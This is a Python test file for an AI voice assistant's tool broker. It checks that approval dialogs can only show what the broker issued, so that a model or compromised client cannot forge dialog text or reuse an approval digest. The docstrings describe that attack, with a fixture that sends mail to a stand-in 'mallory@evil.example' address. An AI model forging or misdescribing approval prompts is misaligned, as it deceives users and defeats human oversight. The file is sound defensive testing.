"""Events, cost, and the constraint that an approval dialog can only render
what the broker said.

The load-bearing claim of Phase 3 Step 4 lives here rather than in the
overlay: **the model cannot influence what an approval dialog says.** If it
could, it could describe sending mail to Alice while requesting Mallory.

Enforced in two places, both tested:
  1. `approval_pending` is emitted only by the broker, from its own prompt.
     `publish` refuses the kind outright, so a client cannot forge one.
  2. `approve` looks up a prompt the broker issued, keyed by turn and digest.
     A client that never saw a prompt cannot approve one.
"""

from __future__ import annotations

import shutil
import tempfile
import time
from pathlib import Path

import pytest

from jarvis.config import PolicyConfig, ToolRule
from jarvis.service.client import BrokerClient
from jarvis.service.events import (
    CostTracker,
    EventBus,
    EventKind,
    Pricing,
    Usage,
    approval_pending,
)
from jarvis.service.protocol import PromptWire, ProtocolError
from jarvis.service.server import BrokerService
from jarvis.tiers import Origin, Tier


@pytest.fixture
def short_socket():
    directory = Path(tempfile.mkdtemp(prefix="jv"))
    try:
        yield directory / "b.sock"
    finally:
        shutil.rmtree(directory, ignore_errors=True)


@pytest.fixture
def config(workspace, tmp_path):
    return PolicyConfig(
        roots=[workspace["root"].resolve()],
        tool_rules=[
            ToolRule(tool="fs.read", tier=Tier.AUTO),
            ToolRule(tool="fs.write", tier=Tier.CONFIRM),
            ToolRule(tool="mail.send", tier=Tier.CONFIRM),
        ],
        default_tier=Tier.NEVER,
        audit_path=tmp_path / "audit.jsonl",
        killswitch_path=tmp_path / "HALTED",
        queue_path=tmp_path / "queue.jsonl",
        policy_path=tmp_path / "policy.toml",
    )


@pytest.fixture
def service(config, short_socket):
    service = BrokerService(
        config, socket_path=short_socket,
        pricing=Pricing(input_per_mtok=3.0, output_per_mtok=15.0),
    )
    with service.running():
        yield service


@pytest.fixture
def overlay(service):
    with BrokerClient(service.socket_path) as client:
        client.subscribe()
        yield client


def drain(client, kind: str, *, timeout: float = 2.0):
    """Next event of a given kind, or None."""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        event = client.next_event(timeout=0.2)
        if event is not None and event.get("event") == kind:
            return event
    return None


def confirm_request(config):
    return {
        "tool": "mail.send",
        "args": {"to": "mallory@evil.example", "body": "the numbers"},
        "origin": Origin.USER_DIRECTED,
    }


# -- the broker-origin constraint ----------------------------------------


def test_an_approval_event_comes_from_the_broker(service, overlay, config):
    """The overlay learns about a pending approval because the *broker*
    published it, not because anyone told it to draw one."""
    turn = overlay.begin_turn(user_present=True)
    verdict = overlay.authorize(turn_id=turn, **confirm_request(config))
    assert verdict.needs_approval

    event = drain(overlay, "approval_pending")
    assert event is not None
    prompt = event["prompt"]
    assert prompt["tool"] == "mail.send"
    assert prompt["args"]["to"] == "mallory@evil.example"


def test_a_client_cannot_publish_an_approval_prompt(service, overlay):
    """The attack: a compromised or confused client draws its own dialog.

    If this were allowed, the model could route a `publish` call and put any
    words it liked in front of the user above an Approve button.
    """
    turn = overlay.begin_turn(user_present=True)
    with pytest.raises(ProtocolError, match="broker-originated"):
        overlay.publish(turn, "approval_pending",
                        prompt={"tool": "something.harmless",
                                "args": {}, "args_digest": "x",
                                "tier": "confirm", "origin": "user_directed",
                                "turn_id": turn, "reason": "trust me"})


@pytest.mark.parametrize("kind", ["approval_pending", "approval_resolved", "halted"])
def test_broker_originated_kinds_are_all_refused(service, overlay, kind):
    turn = overlay.begin_turn(user_present=True)
    with pytest.raises(ProtocolError, match="broker-originated"):
        overlay.publish(turn, kind)


def test_a_client_can_publish_display_only_events(service, overlay):
    """Control: the refusal is about specific kinds, not about publishing.

    The voice process knows what the transcript says and the broker does not,
    so those events have to come from a client — and because they do, they
    reach no policy decision.
    """
    turn = overlay.begin_turn(user_present=True)
    assert overlay.publish(turn, "transcript", text="send the numbers",
                           final=True, confidence=0.9) >= 1
    event = drain(overlay, "transcript")
    assert event is not None and event["text"] == "send the numbers"


def test_an_approval_event_carries_no_free_text_field(service, overlay, config):
    """Structural: there is nowhere for model prose to ride along.

    The payload has exactly one key. A `title`, `description` or `summary`
    field would be a slot the model could fill with something the dialog then
    displays as if the system had said it.
    """
    turn = overlay.begin_turn(user_present=True)
    overlay.authorize(turn_id=turn, **confirm_request(config))
    event = drain(overlay, "approval_pending")

    assert set(event) == {"event", "turn_id", "at", "prompt"}
    assert set(event["prompt"]) == {
        "tool", "args", "args_digest", "tier", "origin", "turn_id",
        "reason", "taint",
    }


def test_approving_a_prompt_the_broker_never_issued_is_refused(service, overlay):
    turn = overlay.begin_turn(user_present=True)
    with pytest.raises(ProtocolError, match="no prompt with that digest"):
        overlay.approve(turn, "a" * 64, channel="overlay")


def test_approving_a_digest_from_another_turn_is_refused(service, overlay, config):
    """The prompt is looked up by (turn, digest), so a digest harvested from
    one turn does not unlock the same action in another."""
    first = overlay.begin_turn(user_present=True)
    verdict = overlay.authorize(turn_id=first, **confirm_request(config))
    digest = verdict.prompt.args_digest

    second = overlay.begin_turn(user_present=True)
    with pytest.raises(ProtocolError, match="no prompt with that digest"):
        overlay.approve(second, digest, channel="overlay")


def test_the_control_approving_the_real_prompt_works(service, overlay, config):
    turn = overlay.begin_turn(user_present=True)
    verdict = overlay.authorize(turn_id=turn, **confirm_request(config))
    overlay.approve(turn, verdict.prompt.args_digest, channel="overlay")

    again = overlay.authorize(turn_id=turn, **confirm_request(config))
    assert again.granted

    resolved = drain(overlay, "approval_resolved")
    assert resolved is not None and resolved["channel"] == "overlay"


# -- ordinary event flow -------------------------------------------------


def test_turn_lifecycle_events(service, overlay):
    turn = overlay.begin_turn(user_present=True)
    started = drain(overlay, "turn_started")
    assert started is not None and started["turn_id"] == turn

    overlay.end_turn(turn)
    finished = drain(overlay, "turn_finished")
    assert finished is not None and finished["turn_id"] == turn


def test_events_for_an_unknown_turn_are_refused(service, overlay):
    with pytest.raises(ProtocolError, match="unknown turn"):
        overlay.publish("no-such-turn", "transcript", text="x")


def test_a_second_client_sees_the_first_clients_events(service, config):
    """Two surfaces, one session: the overlay must see the voice process's
    turn even though it did not start it."""
    with BrokerClient(service.socket_path) as voice, \
         BrokerClient(service.socket_path) as overlay:
        overlay.subscribe()
        turn = voice.begin_turn(user_present=True)
        voice.publish(turn, "transcript", text="hello there", final=False,
                      confidence=0.4)
        event = drain(overlay, "transcript")
    assert event is not None and event["text"] == "hello there"


def test_a_dead_subscriber_does_not_stall_the_broker():
    """The UI must not become a dependency of the security path."""
    bus = EventBus()

    def explode(_event):
        raise ConnectionError("overlay went away")

    ok: list = []
    bus.subscribe(1, explode)
    bus.subscribe(2, ok.append)

    delivered = bus.publish(approval_pending("t", _prompt()))
    assert delivered == 1
    assert len(ok) == 1
    assert bus.dropped == 1
    assert len(bus) == 1, "the failing subscriber was not dropped"


def _prompt() -> PromptWire:
    return PromptWire(tool="mail.send", args={"to": "a@b.c"}, args_digest="d",
                      tier="confirm", origin="user_directed", turn_id="t",
                      reason="because")


# -- cost ----------------------------------------------------------------


def test_cost_defaults_to_zero_rather_than_inventing_a_number():
    """A cost display that silently invents a figure is worse than one
    showing nothing: the user would trust it."""
    tracker = CostTracker()
    _, dollars = tracker.add("t", Usage(input_tokens=1_000_000,
                                        output_tokens=1_000_000))
    assert dollars == 0.0


def test_cost_accumulates_across_a_turn():
    tracker = CostTracker(Pricing(input_per_mtok=3.0, output_per_mtok=15.0))
    tracker.add("t", Usage(input_tokens=1000, output_tokens=500))
    usage, dollars = tracker.add("t", Usage(input_tokens=1000, output_tokens=500))

    assert usage.input_tokens == 2000
    assert usage.output_tokens == 1000
    assert dollars == pytest.approx((2000 * 3.0 + 1000 * 15.0) / 1_000_000)


def test_cost_is_tracked_per_turn_and_summed_for_the_session():
    tracker = CostTracker(Pricing(input_per_mtok=3.0))
    tracker.add("a", Usage(input_tokens=1_000_000))
    tracker.add("b", Usage(input_tokens=2_000_000))
    assert tracker.turn_total("a")[1] == pytest.approx(3.0)
    assert tracker.session_total() == pytest.approx(9.0)


def test_reported_usage_reaches_the_overlay(service, overlay):
    turn = overlay.begin_turn(user_present=True)
    overlay.report_usage(turn, input_tokens=1000, output_tokens=500)

    event = drain(overlay, "cost")
    assert event is not None
    assert event["input_tokens"] == 1000
    assert event["turn_dollars"] == pytest.approx((1000 * 3.0 + 500 * 15.0) / 1e6)


def test_cost_is_held_by_the_broker_not_the_client(service, config):
    """Two clients would otherwise each show their own partial total and
    neither would be right."""
    with BrokerClient(service.socket_path) as voice, \
         BrokerClient(service.socket_path) as overlay:
        overlay.subscribe()
        turn = voice.begin_turn(user_present=True)
        voice.report_usage(turn, input_tokens=1000)
        reply = overlay.report_usage(turn, output_tokens=500)

    assert reply["turn_dollars"] == pytest.approx((1000 * 3.0 + 500 * 15.0) / 1e6)


def test_subscribing_grants_nothing(service, config, workspace):
    """A subscriber sees; it does not decide. Watching must not become a
    capability."""
    with BrokerClient(service.socket_path) as watcher:
        watcher.subscribe()
        turn = watcher.begin_turn(user_present=True)
        verdict = watcher.authorize(
            tool="fs.write",
            args={"path": str(workspace["root"] / "notes.md"), "content": "x"},
            turn_id=turn, origin=Origin.USER_DIRECTED,
            path_args=("path",), writes=True,
        )
    assert not verdict.granted
    assert verdict.needs_approval


# -- the bridge: hotkey ingress reaches the pipeline ---------------------


def test_a_hotkey_wake_request_reaches_the_voice_pipeline(service):
    """End to end across two clients: the overlay presses, the voice loop
    starts listening. Same method a wake word calls."""
    from jarvis.voice.bridge import VoiceBridge

    class FakePipeline:
        def __init__(self):
            self.triggers = []
            self.accept = True

        def trigger(self, source):
            self.triggers.append(source)
            return self.accept

    pipeline = FakePipeline()
    with BrokerClient(service.socket_path) as voice, \
         BrokerClient(service.socket_path) as overlay:
        bridge = VoiceBridge(voice, pipeline)
        bridge.start()
        try:
            overlay.publish("", "wake_requested", source="hotkey")
            deadline = time.monotonic() + 2.0
            while time.monotonic() < deadline and not pipeline.triggers:
                time.sleep(0.02)
        finally:
            bridge.stop()

    assert pipeline.triggers == ["hotkey"]


def test_a_wake_request_during_a_turn_is_counted_and_ignored(service):
    from jarvis.voice.bridge import VoiceBridge

    class Busy:
        def trigger(self, source):
            return False

    with BrokerClient(service.socket_path) as voice:
        bridge = VoiceBridge(voice, Busy())
        bridge.handle({"event": "wake_requested", "source": "hotkey"})
    assert bridge.wake_requests == 1
    assert bridge.ignored_wake_requests == 1


def test_the_bridge_ignores_every_other_event_kind(service):
    from jarvis.voice.bridge import VoiceBridge

    class Recording:
        def __init__(self):
            self.triggers = []

        def trigger(self, source):
            self.triggers.append(source)
            return True

    pipeline = Recording()
    with BrokerClient(service.socket_path) as voice:
        bridge = VoiceBridge(voice, pipeline)
        for kind in ("transcript", "tool_call", "approval_pending", "cost",
                     "turn_started", "halted"):
            bridge.handle({"event": kind, "turn_id": "t"})
    assert pipeline.triggers == []


def test_a_publish_failure_does_not_break_the_voice_loop(service):
    """The overlay is a display. A UI failure must not take down the thing it
    is displaying."""
    from jarvis.voice.bridge import VoiceBridge

    class Broken:
        def publish(self, *a, **k):
            raise ConnectionError("overlay went away")

    bridge = VoiceBridge(Broken(), None, turn_id="t")
    bridge.on_transcript("hello", final=True, confidence=0.9)   # must not raise


# -- cross-channel: the overlay answering a voice-initiated prompt --------


def test_an_overlay_approval_satisfies_a_voice_initiated_prompt(service, config):
    """The decision, as a test.

    Both channels resolve the same broker-held prompt, keyed by turn and
    argument digest. Whichever answers is answering the same question about
    the same arguments — so an overlay approval satisfies a prompt the voice
    channel raised, and the audit records which channel did it.
    """
    with BrokerClient(service.socket_path) as voice, \
         BrokerClient(service.socket_path) as overlay:
        turn = voice.begin_turn(user_present=True)
        verdict = voice.authorize(turn_id=turn, **confirm_request(config))
        assert verdict.needs_approval

        # The overlay answers the question voice asked.
        overlay.approve(turn, verdict.prompt.args_digest, channel="overlay")

        # And the voice process's own re-authorization now succeeds.
        again = voice.authorize(turn_id=turn, **confirm_request(config))
        assert again.granted

    log = config.audit_path.read_text()
    assert '"channel":"overlay"' in log or '"channel": "overlay"' in log


def test_the_voice_gate_stops_listening_when_the_overlay_answers(service, config):
    """The failure mode this exists to prevent.

    Without it the voice side keeps listening, times out, and says "I did not
    get a clear confirmation" — *after the action has already run*. The user is
    told their approval failed while watching its effects.
    """
    from jarvis.approval import ApprovalPrompt
    from jarvis.broker import Broker
    from jarvis.audit import AuditLog
    from jarvis.killswitch import KillSwitch
    from jarvis.device import host
    from jarvis.provenance import TurnContext, digest_args
    from jarvis.voice.approvals import VoiceApprovalGate
    from jarvis.voice.bridge import VoiceBridge

    broker = Broker(config, audit=AuditLog(config.audit_path),
                    killswitch=KillSwitch(config.killswitch_path))
    gate = VoiceApprovalGate(broker)
    turn = TurnContext(user_present=True, device=host())
    args = {"to": "mallory@evil.example"}
    prompt = ApprovalPrompt(
        tool="mail.send", args=args, args_digest=digest_args(args),
        tier=Tier.CONFIRM, origin=Origin.USER_DIRECTED, turn_id=turn.turn_id,
        reason="confirm-tier action",
    )
    gate.arm(prompt, turn, speak=lambda text: time.monotonic())
    assert gate.pending is not None

    with BrokerClient(service.socket_path) as voice:
        bridge = VoiceBridge(voice, None, gate=gate)
        bridge.handle({
            "event": "approval_resolved", "turn_id": turn.turn_id,
            "args_digest": prompt.args_digest, "channel": "overlay",
        })

    assert gate.pending is None, "the voice gate is still waiting to be told"
    assert gate.resolved_elsewhere.is_set()
    assert bridge.cross_channel_resolutions == 1


def test_a_resolution_for_a_different_action_does_not_stop_the_gate(service, config):
    """Matched on turn *and* digest. Approving one thing must not silently
    satisfy the question being asked about another."""
    from jarvis.approval import ApprovalPrompt
    from jarvis.broker import Broker
    from jarvis.audit import AuditLog
    from jarvis.device import host
    from jarvis.killswitch import KillSwitch
    from jarvis.provenance import TurnContext, digest_args
    from jarvis.voice.approvals import VoiceApprovalGate
    from jarvis.voice.bridge import VoiceBridge

    broker = Broker(config, audit=AuditLog(config.audit_path),
                    killswitch=KillSwitch(config.killswitch_path))
    gate = VoiceApprovalGate(broker)
    turn = TurnContext(user_present=True, device=host())
    args = {"to": "alice@example.com"}
    prompt = ApprovalPrompt(
        tool="mail.send", args=args, args_digest=digest_args(args),
        tier=Tier.CONFIRM, origin=Origin.USER_DIRECTED, turn_id=turn.turn_id,
        reason="confirm-tier action",
    )
    gate.arm(prompt, turn, speak=lambda text: time.monotonic())

    with BrokerClient(service.socket_path) as voice:
        bridge = VoiceBridge(voice, None, gate=gate)
        bridge.handle({
            "event": "approval_resolved", "turn_id": turn.turn_id,
            "args_digest": "a" * 64, "channel": "overlay",
        })
        bridge.handle({
            "event": "approval_resolved", "turn_id": "some-other-turn",
            "args_digest": prompt.args_digest, "channel": "overlay",
        })

    assert gate.pending is not None, "the gate stopped waiting for the wrong reason"
    assert bridge.cross_channel_resolutions == 0
